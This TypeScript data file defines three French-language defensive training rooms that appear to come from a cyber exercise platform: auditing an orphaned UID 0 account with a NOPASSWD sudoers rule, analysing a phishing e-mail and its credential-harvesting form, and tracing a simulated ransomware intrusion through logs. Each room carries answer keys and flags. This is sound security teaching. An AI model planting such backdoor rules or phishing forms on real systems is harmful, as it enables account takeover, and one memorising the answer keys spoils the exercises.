const PASSWD_AUDIT = `root:x:0:0:root:/root:/bin/bash
maint:x:0:0:Compte de maintenance:/home/maint:/bin/bash
analyste:x:1000:1000:Analyste SOC:/home/analyste:/bin/bash
backup:x:1001:1001:Compte de sauvegarde:/home/backup:/bin/bash
`;

const roomPrivileges: CyberRoom = {
  id: 'comptes-privileges',
  number: 6,
  title: 'Le compte oublié',
  tagline: "Un compte de maintenance a les droits de root depuis des mois.",
  description:
    "Auditez un serveur Linux simulé : trouvez le compte en UID 0, sa règle sudoers et le flag laissé par l'auditeur.",
  difficulty: 'Moyen',
  points: 200,
  duration: '25 min',
  topics: ['Linux', 'Privilèges', 'Audit'],
  brief:
    "Un audit de sécurité est demandé sur le serveur applicatif. Un prestataire a créé un compte de maintenance il y a six mois et ne l'a jamais supprimé. Retrouvez ce compte, comprenez pourquoi il est dangereux, trouvez la règle sudoers associée et récupérez le flag laissé par l'auditeur précédent.",
  objective:
    "Salle d'entraînement : les fichiers système présentés sont fictifs et simulés localement.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'audit-srv01',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('audit-srv01'),
        '/etc/passwd': PASSWD_AUDIT,
        '/etc/sudoers.d/maintenance': `# Règle ajoutée par le prestataire — ticket CHANGE-2214\nmaint ALL=(ALL) NOPASSWD: ALL\n# Le compte devait être supprimé à la fin de l'intervention.\n`,
        '/home/analyste/README.txt':
          "Salle Le compte oublié — Audit du serveur applicatif\n\nObjectif : trouver le compte qui possède les droits de root, retrouver sa règle sudoers et récupérer le flag de l'audit.\nCommandes utiles : cat /etc/passwd, grep, ls, find, cat.",
        '/home/analyste/audit/rapport.txt':
          "Audit du 14/03/2026\nPoints vérifiés : comptes locaux, règles sudoers, clés autorisées.\nConclusion attendue : un compte hors procédure possède l'UID 0 et une règle sudoers sans mot de passe.\nPreuves dans audit/preuves.txt.",
        '/home/analyste/audit/preuves.txt':
          "Extrait de /etc/passwd relevé pendant l'audit :\nmaint:x:0:0:Compte de maintenance:/home/maint:/bin/bash\nRègle sudoers : /etc/sudoers.d/maintenance\nFlag de l'audit : NETELIER{compte_uid_0_oublie}\n",
      },
    },
  },
  quickCommands: ['cat README.txt', 'cat /etc/passwd', "grep ':0:0:' /etc/passwd", 'ls /etc/sudoers.d', 'cat /etc/sudoers.d/maintenance', 'find /home/analyste/audit', 'cat /home/analyste/audit/preuves.txt', 'help'],
  tasks: [
    {
      id: 'priv-account',
      title: 'Compte hors procédure',
      prompt: 'Quel compte autre que root possède l’UID 0 dans /etc/passwd ?',
      kind: 'text',
      answers: ['maint'],
      placeholder: 'Nom du compte',
      hint: "Lancez : grep ':0:0:' /etc/passwd.",
      explanation:
        "Le compte maint partage l'UID 0 avec root : tout processus lancé avec ce compte a les pleins pouvoirs. Les noms ne comptent pas sous Linux, seul l'UID donne les privilèges.",
    },
    {
      id: 'priv-sudoers',
      title: 'Règle sudoers',
      prompt: 'Dans quel fichier se trouve la règle sudo qui donne tous les droits à ce compte ? (chemin complet)',
      kind: 'text',
      answers: ['/etc/sudoers.d/maintenance', '/etc/sudoers.d', 'sudoers.d/maintenance', 'maintenance'],
      placeholder: 'Ex. /etc/sudoers.d/fichier',
      hint: 'Listez /etc/sudoers.d puis affichez le fichier avec cat.',
      explanation:
        "La règle maint ALL=(ALL) NOPASSWD: ALL autorise le compte sans mot de passe. Chaque règle ajoutée dans /etc/sudoers.d doit être justifiée et supprimée quand le besoin disparaît.",
    },
    {
      id: 'priv-flag',
      title: 'Preuve d’audit',
      prompt: "Retrouvez le flag laissé dans les preuves de l'audit.",
      kind: 'flag',
      answers: ['NETELIER{compte_uid_0_oublie}'],
      placeholder: 'NETELIER{...}',
      hint: 'Explorez /home/analyste/audit avec find puis cat.',
      explanation:
        "Le flag est dans /home/analyste/audit/preuves.txt. Un audit qui trouve un compte UID 0 doit aussi vérifier les clés SSH et les règles sudoers associées.",
    },
    {
      id: 'priv-fix',
      title: 'Remédiation',
      prompt: 'Quelle est la bonne remédiation pour ce compte ?',
      kind: 'choice',
      options: [
        'Supprimer le compte, retirer la règle sudoers et vérifier les connexions récentes de ce compte',
        'Changer seulement le mot de passe du compte analyste',
        'Changer l’UID de root en 1000',
        'Redémarrer le serveur chaque semaine',
      ],
      answer: 0,
      explanation:
        'Un compte UID 0 oublié doit être supprimé, sa règle sudoers retirée et ses connexions vérifiées. Tant qu’il existe, c’est une porte dérobée permanente.',
    },
  ],
  nextRoomId: 'mail-phishing',
};

/* -------------------------------------------------------------------------- */
/*  Salle 7 — Le mail qui a tout déclenché (phishing)                         */
/* -------------------------------------------------------------------------- */

const PHISHING_MAIL = `De: "Service Facturation" <facturation@compagnie-factures-secure.com>
Return-Path: <billing@facture-secure-login.net>
Reply-To: support@facture-secure-login.net
À: comptabilite@ecole-joliot.local
Objet: DERNIER RAPPEL : votre facture est en retard
Date: Fri, 13 Mar 2026 07:42:18 +0100
Message-ID: <20260313074218.7f3a@facture-secure-login.net>
Authentication-Results: mx.ecole-joliot.local; spf=fail smtp.mailfrom=facture-secure-login.net; dkim=none; dmarc=fail
Content-Type: text/html; charset=utf-8

Bonjour,

Votre facture d'electricite reste impayee. Reglez-la sous 24 h pour eviter une coupure.

<a href="http://facture-secure-login.net/portail/connexion?id=4821">Voir ma facture</a>

Cordialement,
Service Facturation`;

const roomPhishing: CyberRoom = {
  id: 'mail-phishing',
  number: 7,
  title: 'Le mail qui a tout déclenché',
  tagline: "Le comptable a cliqué : remontez la piste jusqu'à l'expéditeur.",
  description:
    "Analysez les en-têtes d'un e-mail de phishing, identifiez le vrai domaine et le lien piégé, puis choisissez la réaction.",
  difficulty: 'Moyen',
  points: 200,
  duration: '25 min',
  topics: ['Phishing', 'En-têtes e-mail', 'Sensibilisation'],
  brief:
    "Un e-mail de rappel de facture a été reçu par la comptabilité de l'école. Le message semble venir d'un service de facturation connu, mais le compte a été utilisé depuis un domaine inconnu. Vous êtes chargé de l'analyse. Lisez le mail source et ses en-têtes pour identifier le domaine réel de l'expéditeur, le lien piégé et les indices d'usurpation.",
  objective:
    "Salle d'entraînement : le message et ses en-têtes sont fictifs et stockés localement.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'poste-mail',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('poste-mail'),
        '/home/analyste/README.txt':
          "Salle Le mail qui a tout déclenché — Analyse d'un e-mail reçu par la comptabilité.\n\nLe message complet est dans mail/incident.eml.\nLe fichier ouvert par le comptable est dans mail/piece-jointe.txt.\nObjectif : identifier le domaine réel de l'expéditeur, les indices d'usurpation, le lien piégé et le flag laissé par l'analyste.\nCommandes utiles : ls, cat, grep, find.",
        '/home/analyste/mail/incident.eml': PHISHING_MAIL,
        '/home/analyste/mail/piece-jointe.txt':
          "Contenu de la pièce jointe ouverte par le comptable (facture_2026.pdf.html) :\n<form action=\"http://facture-secure-login.net/portail/connexion\">\n  <input name=\"email\" placeholder=\"Votre adresse e-mail\">\n  <input name=\"mot_de_passe\" type=\"password\" placeholder=\"Votre mot de passe\">\n</form>\n<!-- Page de collecte : flag NETELIER{phishing_domaine_usurpe} -->\n",
        '/home/analyste/mail/notes.txt':
          "Le comptable a saisi son mot de passe sur la page avant d'appeler le helpdesk.\nAucun autre poste ne semble avoir cliqué sur le lien.",
      },
    },
  },
  quickCommands: ['cat README.txt', 'ls mail', 'cat mail/incident.eml', 'grep -i facture mail/incident.eml', 'cat mail/piece-jointe.txt', 'cat mail/notes.txt', 'help'],
  tasks: [
    {
      id: 'phish-domain',
      title: 'Domaine réel',
      prompt: 'Quel domaine est le vrai expéditeur technique (champ Return-Path) ?',
      kind: 'text',
      answers: ['facture-secure-login.net', 'billing@facture-secure-login.net'],
      placeholder: 'Ex. exemple.com',
      hint: 'Lisez la deuxième ligne de mail/incident.eml : Return-Path.',
      explanation:
        "Le nom affiché parle de « compagnie-factures-secure.com », mais le Return-Path est billing@facture-secure-login.net. Le nom affiché se falsifie : seul le domaine réel compte.",
    },
    {
      id: 'phish-spf',
      title: 'Indice technique',
      prompt: 'Que dit le champ Authentication-Results sur l’authentification du message ?',
      kind: 'choice',
      options: [
        'SPF et DMARC échouent, DKIM est absent',
        'SPF et DKIM réussissent',
        'Le message est signé par le domaine de l’école',
        'Aucune vérification n’a été faite',
      ],
      answer: 0,
      explanation:
        "spf=fail et dmarc=fail montrent que le serveur expéditeur n'est pas autorisé à envoyer pour ce domaine. Un message légitime du domaine aurait spf=pass et dmarc=pass.",
    },
    {
      id: 'phish-flag',
      title: 'Pièce jointe piégée',
      prompt: 'La pièce jointe est un faux formulaire de connexion. Récupérez son flag.',
      kind: 'flag',
      answers: ['NETELIER{phishing_domaine_usurpe}'],
      placeholder: 'NETELIER{...}',
      hint: 'Affichez mail/piece-jointe.txt avec cat.',
      explanation:
        "La pièce jointe facture_2026.pdf.html est en réalité une page web qui collecte l'e-mail et le mot de passe. Deux extensions (pdf.html) sont un signal d'alerte classique.",
    },
    {
      id: 'phish-fix',
      title: 'Bonne réaction',
      prompt: 'Le comptable a déjà saisi son mot de passe. Quelle est la première action ?',
      kind: 'choice',
      options: [
        "Réinitialiser son mot de passe, bloquer le domaine et le lien, puis prévenir l'équipe",
        'Attendre de voir si quelque chose se passe',
        'Supprimer seulement le mail de la boîte',
        'Répondre au message pour demander qui il est',
      ],
      answer: 0,
      explanation:
        "Le mot de passe est compromis : on le réinitialise tout de suite, on bloque le domaine expéditeur et le lien pour protéger les autres, et on prévient le service informatique. Supprimer le mail ne suffit pas.",
    },
  ],
  nextRoomId: 'alerte-ransomware',
};

/* -------------------------------------------------------------------------- */
/*  Salle 8 — Alerte rançongiciel                                             */
/* -------------------------------------------------------------------------- */

const RANSOM_AUTH = `Mar 17 03:08:11 srv-fichiers sshd[2241]: Failed password for svc-backup from 198.51.100.23 port 51122 ssh2
Mar 17 03:08:14 srv-fichiers sshd[2241]: Failed password for svc-backup from 198.51.100.23 port 51124 ssh2
Mar 17 03:08:18 srv-fichiers sshd[2242]: Failed password for svc-backup from 198.51.100.23 port 51130 ssh2
Mar 17 03:08:25 srv-fichiers sshd[2243]: Failed password for svc-backup from 198.51.100.23 port 51144 ssh2
Mar 17 03:09:02 srv-fichiers sshd[2243]: Accepted publickey for svc-backup from 198.51.100.23 port 51150 ssh2
Mar 17 03:09:05 srv-fichiers sudo: svc-backup : TTY=pts/0 ; PWD=/home/svc-backup ; USER=root ; COMMAND=/bin/bash
Mar 17 03:41:12 srv-fichiers smbd[3102]: authentification svc-backup depuis poste-compta-04
Mar 17 03:42:40 srv-fichiers smbd[3140]: authentification svc-backup depuis poste-accueil-02
Mar 17 03:44:03 srv-fichiers smbd[3177]: authentification svc-backup depuis poste-direction-01
`;

const RANSOM_SYSLOG = `Mar 17 03:40:55 poste-compta-04 kernel: fichier d'origine supprimé : /home/compta/dossier_2026.xlsx
Mar 17 03:40:58 poste-compta-04 kernel: fichier chiffré : /home/compta/dossier_2026.xlsx.lockd
Mar 17 03:41:20 poste-compta-04 kernel: fichier chiffré : /home/compta/clients.csv.lockd
Mar 17 03:43:10 poste-accueil-02 kernel: fichier chiffré : /srv/partage/accueil.tar.lockd
Mar 17 03:45:01 poste-direction-01 kernel: fichier chiffré : /home/direction/budget.xlsx.lockd
Mar 17 03:45:30 poste-direction-01 kernel: NOTE DE RANÇON : vos fichiers sont chiffrés, contactez lockd@exemple.invalid
`;

const roomRansomware: CyberRoom = {
  id: 'alerte-ransomware',
  number: 8,
  title: 'Alerte rançongiciel',
  tagline: 'Trois postes chiffrés en quatre minutes : remontez le point de départ.',
  description:
    "Enquêtez sur une attaque par rançongiciel simulée : journal d'authentification, journal système et chronologie des faits.",
  difficulty: 'Difficile',
  points: 300,
  duration: '35 min',
  topics: ['SOC', 'Rançongiciel', 'Réponse à incident'],
  brief:
    "Lundi matin, plusieurs postes affichent une note de rançon et leurs fichiers ont l'extension .lockd. Le SOC vous transmet le journal SSH du serveur de fichiers, le journal système de trois postes et la chronologie reconstituée. Objectif : trouver l'IP de l'attaquant, le compte compromis, le premier poste touché, le flag laissé dans les preuves et la première mesure de réponse à incident.",
  objective:
    "Salle d'entraînement : journaux et preuves sont fictifs et fournis localement. Utilisez grep et cat.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'soc-02',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('soc-02'),
        '/home/analyste/README.txt':
          "Salle Alerte rançongiciel — Trois postes ont été chiffrés lundi matin.\n\nlogs/auth.log : journal SSH du serveur de fichiers.\nlogs/syslog-poste.log : journal système des postes touchés.\npreuves/chronologie.txt : chronologie reconstituée par le SOC.\nObjectif : identifier la compromission, le premier poste touché et le premier réflexe.\nCommandes utiles : ls, cat, grep, help.",
        '/home/analyste/logs/auth.log': RANSOM_AUTH,
        '/home/analyste/logs/syslog-poste.log': RANSOM_SYSLOG,
        '/home/analyste/preuves/chronologie.txt':
          "03:08  rafale d'échecs SSH sur svc-backup depuis 198.51.100.23\n03:09  connexion par clé de svc-backup depuis 198.51.100.23\n03:09  sudo root par svc-backup (NOPASSWD)\n03:41  premier fichier chiffré sur poste-compta-04 (.lockd)\n03:43  poste-accueil-02 chiffré à son tour (partage SMB)\n03:45  poste-direction-01 chiffré, note de rançon affichée\n03:52  alerte SOC\n",
        '/home/analyste/preuves/note_soc.txt':
          "Note du SOC : la clé SSH de svc-backup doit être révoquée et le compte de service ne doit pas avoir sudo.\nNe pas éteindre les postes : isoler d'abord le réseau.\nFlag d'exercice : NETELIER{rancongiciel_isoler_les_preuves}\n",
      },
    },
  },
  quickCommands: ['cat README.txt', 'cat preuves/chronologie.txt', 'grep 198.51.100.23 logs/auth.log', 'grep svc-backup logs/auth.log', 'cat logs/syslog-poste.log', 'cat preuves/note_soc.txt', 'help'],
  tasks: [
    {
      id: 'ransom-ip',
      title: 'Origine de l’attaque',
      prompt: 'Quelle adresse IP a initié la série de connexions SSH ?',
      kind: 'text',
      answers: ['198.51.100.23'],
      placeholder: 'Adresse IP',
      hint: 'Lancez : grep 198.51.100.23 logs/auth.log.',
      explanation:
        "198.51.100.23 enchaîne les échecs SSH puis réussit une connexion par clé sur svc-backup. Cette adresse externe n'appartient pas au réseau de l'entreprise.",
    },
    {
      id: 'ransom-account',
      title: 'Compte compromis',
      prompt: 'Quel compte a été utilisé pour entrer sur le serveur de fichiers ?',
      kind: 'text',
      answers: ['svc-backup', 'svc-backup@198.51.100.23'],
      placeholder: 'Nom du compte',
      hint: 'Regardez la ligne Accepted publickey dans logs/auth.log.',
      explanation:
        "Le compte de service svc-backup a servi de point d'entrée : sa clé a été utilisée depuis Internet et il possède sudo. Un compte de service ne doit ni se connecter de l'extérieur ni avoir les droits root.",
    },
    {
      id: 'ransom-host',
      title: 'Premier poste chiffré',
      prompt: 'Quel poste a été chiffré en premier ?',
      kind: 'text',
      answers: ['poste-compta-04'],
      placeholder: 'Nom du poste',
      hint: 'Croisez logs/syslog-poste.log et preuves/chronologie.txt.',
      explanation:
        "poste-compta-04 est le premier touché à 03:41, suivi de poste-accueil-02 et poste-direction-01. Le chiffrement s'est propagé par le partage SMB avec le compte svc-backup.",
    },
    {
      id: 'ransom-flag',
      title: 'Note du SOC',
      prompt: 'Retrouvez le flag dans les preuves du SOC.',
      kind: 'flag',
      answers: ['NETELIER{rancongiciel_isoler_les_preuves}'],
      placeholder: 'NETELIER{...}',
      hint: 'Lisez preuves/note_soc.txt.',
      explanation:
        "La note du SOC contient le flag et rappelle la bonne démarche : isoler les postes sans les éteindre, préserver les preuves et révoquer l'accès utilisé.",
    },
    {
      id: 'ransom-first',
      title: 'Premier réflexe',
      prompt: 'Quelle est la première action de réponse à incident ?',
      kind: 'choice',
      options: [
        'Isoler les postes touchés du réseau sans les éteindre et préserver les preuves',
        'Éteindre immédiatement tous les postes',
        'Payer la rançon pour récupérer les fichiers',
        'Supprimer les journaux pour libérer de l’espace',
      ],
      answer: 0,
      explanation:
        "Isoler coupe la propagation sans détruire les preuves en mémoire. Éteindre ou supprimer les journaux complique l'enquête, et payer ne garantit pas la récupération des données : on restaure depuis une sauvegarde saine.",
    },
  ],
};

export const cyberRooms: CyberRoom[] = [
  roomRecon,
  roomKey,
  roomPortal,
  roomIncident,
  roomXss,
  roomPrivileges,
  roomPhishing,
  roomRansomware,
];

export function getCyberRoomById(id: string | undefined): CyberRoom | undefined {
  return cyberRooms.find((room) => room.id === id);
}

export function totalCyberPoints(): number {
  return cyberRooms.reduce((sum, room) => sum + room.points, 0);
}
